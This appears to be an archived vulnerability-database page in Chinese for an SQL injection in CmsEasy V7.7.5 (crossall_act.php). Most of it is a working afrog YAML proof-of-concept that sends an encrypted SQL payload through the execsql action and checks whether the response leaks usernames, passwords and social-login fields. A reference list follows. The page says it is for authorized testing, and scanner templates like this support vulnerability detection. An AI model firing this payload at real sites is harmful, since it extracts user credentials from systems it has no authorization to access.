---
title: 'cmseasy-crossall-act-php-sql-injection: CmsEasy crossall_act.php SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cmseasy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmseasy-crossall-act-php-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/m_BVJHexjGSSYur05f65k6hKd0WLqsY_BRQg-x7oJmi03q3KglNjq91wgh8T0vVTjjChRBJpGoaY5_yGr4fZpCpM0Hh_EORIf4aTJVb6xgf8fYzAFTNNUAXJZAQR5zwn
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CmsEasy-crossall_act.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/100700.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/CmsEasy_crossall_act.php_SQL_injection_vulnerability.json
- https://avd.aliyun.com/detail?id=AVD-2021-890455
- https://s4e.io/tools/cmseasy-crossall-act-sql-injection-scanner
- https://stack.chaitin.com/poc/detail/649
- https://github.com/MzzdToT/CmsEasy_sql
- https://zhuanlan.zhihu.com/p/697349591
- https://blog.csdn.net/m0_68533808/article/details/141114490
- https://juejin.cn/post/7011428202643980324
---

# cmseasy-crossall-act-php-sql-injection: CmsEasy crossall_act.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m_BVJHexjGSSYur05f65k6hKd0WLqsY_BRQg-x7oJmi03q3KglNjq91wgh8T0vVTjjChRBJpGoaY5_yGr4fZpCpM0Hh_EORIf4aTJVb6xgf8fYzAFTNNUAXJZAQR5zwn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cmseasy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CmsEasy 存在SQL注入漏洞，通过文件 service.php 加密SQL语句执行即可执行任意SQL命令。影响版本:CmsEasy V7.7.5_20210919 body="cmseasyedit"

## PoC

```yaml
id: cmseasy-crossall-act-php-sql-injection

info:
  name: CmsEasy crossall_act.php SQL注入漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |-
    CmsEasy 存在SQL注入漏洞，通过文件 service.php 加密SQL语句执行即可执行任意SQL命令。影响版本:CmsEasy V7.7.5_20210919 body="cmseasyedit"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/CmsEasy%20crossall_act.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: cmseasy,sqlinjection
  created: 2024/01/01

rules:
  r0:
    request:
      method: GET
      path: /?case=crossall&act=execsql&sql=Ud-ZGLMFKBOhqavNJNK5WRCu9igJtYN1rVCO8hMFRM8NIKe6qmhRfWexXUiOqRN4aCe9aUie4Rtw5
    expression: response.status == 200 && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":') && response.body.bcontains(b'"userid":') && response.body.bcontains(b'"qqlogin":') && response.body.bcontains(b'"alipaylogin":') && response.body.bcontains(b'"wechatlogin":')
expression: r0()
```

独立文件：[`pocs/2025/2025_cmseasy-crossall-act-php-sql-injection-cmseasy-crossall-act-php-sql注入漏洞.yaml`](../../pocs/2025/2025_cmseasy-crossall-act-php-sql-injection-cmseasy-crossall-act-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmseasy-crossall-act-php-sql-injection.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CmsEasy-crossall_act.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/100700.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/CmsEasy_crossall_act.php_SQL_injection_vulnerability.json
- https://avd.aliyun.com/detail?id=AVD-2021-890455
- https://s4e.io/tools/cmseasy-crossall-act-sql-injection-scanner
- https://stack.chaitin.com/poc/detail/649
- https://github.com/MzzdToT/CmsEasy_sql
- https://zhuanlan.zhihu.com/p/697349591
- https://blog.csdn.net/m0_68533808/article/details/141114490
- https://juejin.cn/post/7011428202643980324
